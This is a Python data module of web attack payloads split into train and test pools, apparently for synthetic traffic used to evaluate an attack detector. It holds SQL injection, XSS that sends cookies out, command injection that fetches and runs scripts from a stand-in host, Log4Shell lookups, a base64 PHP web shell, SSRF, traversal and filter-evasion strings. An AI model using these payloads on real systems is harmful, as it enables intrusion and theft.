"""
Attack material for synthetic traffic, split into TRAIN and TEST pools.

Why split payloads and not just rows? If the same "' OR 1=1--" string
appears in both training and test data, a model can score perfectly by
memorising strings, and we'd learn nothing about how it handles an attack
it hasn't seen. So every family has two disjoint pools: the test pool uses
different techniques (time-based SQLi instead of tautologies, <svg> instead
of <script>, obfuscated Log4Shell...). The test score then measures
generalisation, which is the only thing that matters against real attackers.

Payloads are stored DECODED. The generator URL-encodes them in varying
ways (fully, partially, twice) when it writes a request, like real tools.
"""

PAYLOADS: dict[str, dict[str, tuple[str, ...]]] = {
    "sqli": {
        "train": (
            "1' OR '1'='1",
            "1 OR 1=1--",
            "' UNION SELECT username,password FROM users--",
            "1; DROP TABLE users--",
            "admin'--",
            "1' AND 1=1#",
            "1' ORDER BY 3--",
        ),
        "test": (
            "1' AND SLEEP(5)--",
            "1 UNION ALL SELECT NULL,NULL,version()--",
            "' OR 'x'='x",
            "1'; WAITFOR DELAY '0:0:5'--",
            "1 AND (SELECT COUNT(*) FROM information_schema.tables)>0",
            "-1' UNION SELECT table_name FROM information_schema.tables--",
            # Evasions our Step 2 rules miss: comments as spaces, mixed case,
            # BETWEEN instead of =, blind char-by-char extraction, nesting.
            "1/**/oR/**/2>1",
            "1' oR 2 bEtWeEn 1 aNd 3-- -",
            "1 AND ASCII(SUBSTRING(user(),1,1))>64",
            "1)) OR ((1=1",
        ),
    },
    "xss": {
        "train": (
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "\"><script>document.location='http://evil.example/'+document.cookie</script>",
            "javascript:alert(document.domain)",
        ),
        "test": (
            "<svg onload=alert(1)>",
            "<body onload=alert('x')>",
            "<iframe src=javascript:alert(1)>",
            "'><img src=1 onerror=prompt(1)>",
            "<details open ontoggle=alert(1)>",
            "<a href=jav&#x61;script:alert(1)>x</a>",   # HTML entity hides "javascript"
        ),
    },
    "traversal": {
        "train": (
            "../../../../etc/passwd",
            "../../../../windows/win.ini",
            "....//....//....//etc/passwd",
            "../../../etc/hosts",
        ),
        "test": (
            "../../../../../proc/self/environ",
            "..\\..\\..\\boot.ini",
            "/var/www/../../etc/shadow",
            "../../../../root/.ssh/id_rsa",
            "%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd",      # overlong UTF-8 dots
        ),
    },
    "cmdi": {
        "train": (
            "127.0.0.1; cat /etc/passwd",
            "127.0.0.1 | id",
            "$(whoami)",
            "`uname -a`",
        ),
        "test": (
            "127.0.0.1 && curl http://evil.example/x.sh | sh",
            "1;wget http://evil.example/b -O /tmp/b",
            "127.0.0.1 || ping -c 10 127.0.0.1",
            "$(cat /etc/shadow)",
            "x;cat${IFS}/etc/passwd",                    # ${IFS} instead of a space
        ),
    },
    "ssrf": {
        "train": (
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:6379/",
            "file:///etc/passwd",
        ),
        "test": (
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://localhost:8080/admin",
            "gopher://127.0.0.1:25/",
            # The metadata / loopback address written so a regex won't see it.
            "http://2852039166/latest/meta-data/",
            "http://[::ffff:a9fe:a9fe]/",
            "http://0x7f000001:6379/",
        ),
    },
    "log4shell": {
        "train": (
            "${jndi:ldap://evil.example:1389/a}",
            "${jndi:rmi://evil.example/x}",
        ),
        "test": (
            "${${lower:j}ndi:ldap://evil.example/a}",
            "${jndi:dns://evil.example/b}",
        ),
    },
    # Paths that scanners probe for: secrets, backups, admin panels.
    # Sends a user from our login page to an attacker's look-alike site.
    "open_redirect": {
        "train": (
            "https://attacker.example/login",
            "//attacker.example/",
            "http://shop.example.com.attacker.example/",
        ),
        "test": (
            "https:attacker.example/login",                # no slashes: browsers still go
            "https:/attacker.example/",
            "\\/attacker.example/",                       # \/ is read as //
            "\\\\attacker.example\\login",                 # \\host works like //host
        ),
    },
    # Raw CR/LF in a value that ends up in a response header: forged headers.
    "crlf": {
        "train": (
            "/home\r\nSet-Cookie: session=attacker",
            "en\r\nLocation: https://attacker.example/",
            "x\r\nX-Injected: 1",
        ),
        "test": (
            "/\nSet-Cookie: admin=1",                     # LF alone
            "fr\r\n\r\nHTTP/1.1 200 OK\r\nContent-Length: 0",  # response splitting
            "/\u560a\u560dSet-Cookie: x=1",               # U+560A/U+560D: some servers keep
                                                         # only the low byte, 0x0A 0x0D
        ),
    },
    # Make the app include a file or stream of the attacker's choosing.
    "file_inclusion": {
        "train": (
            "php://filter/convert.base64-encode/resource=index.php",
            "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==",
            "expect://id",
        ),
        "test": (
            "PHP://filter/read=string.rot13/resource=config.php",
            "zip://uploads/avatar.jpg#shell.php",
            "http://files.attacker.example/shell.txt",     # remote inclusion
            "\\\\attacker.example\\share\\shell.php",   # Windows UNC path
        ),
    },
    "scanner_paths": {
        "train": (
            "/.env", "/.git/config", "/wp-admin/", "/phpmyadmin/", "/admin.php",
            "/backup.zip", "/config.php.bak", "/.htaccess", "/server-status",
            "/wp-config.php", "/db.sql", "/.DS_Store", "/actuator/env", "/console",
            "/.aws/credentials", "/xmlrpc.php",
        ),
        "test": (
            "/.env.production", "/.git/HEAD", "/administrator/", "/pma/",
            "/admin/login.jsp", "/site.tar.gz", "/web.config.old", "/.htpasswd",
            "/server-info", "/wp-json/wp/v2/users", "/dump.sql", "/.svn/entries",
            "/actuator/heapdump", "/manager/html", "/.ssh/id_rsa", "/cgi-bin/test.cgi",
        ),
    },
    # User-Agents of attack tools that don't bother to hide.
    "tool_user_agents": {
        "train": (
            "sqlmap/1.8.4#stable (https://sqlmap.org)",
            "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)",
            "gobuster/3.6",
            "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
        ),
        "test": (
            "Mozilla/5.0 Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
            "Fuzz Faster U Fool v2.1.0-dev (ffuf)",
            "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)",
            "feroxbuster/2.10.4",
        ),
    },
    # Login endpoints that brute-force tools hammer.
    "login_paths": {
        "train": ("/login", "/wp-login.php"),
        "test": ("/api/v1/auth/login", "/admin/login"),
    },
}

# Families whose payloads are inserted into request fields as strings.
INJECTION_FAMILIES: tuple[str, ...] = ("sqli", "xss", "traversal", "cmdi", "ssrf", "log4shell",
                                       "open_redirect", "crlf", "file_inclusion")


def pool(family: str, split: str) -> tuple[str, ...]:
    if split not in ("train", "test"):
        raise ValueError(f"split must be 'train' or 'test', not {split!r}")
    return PAYLOADS[family][split]
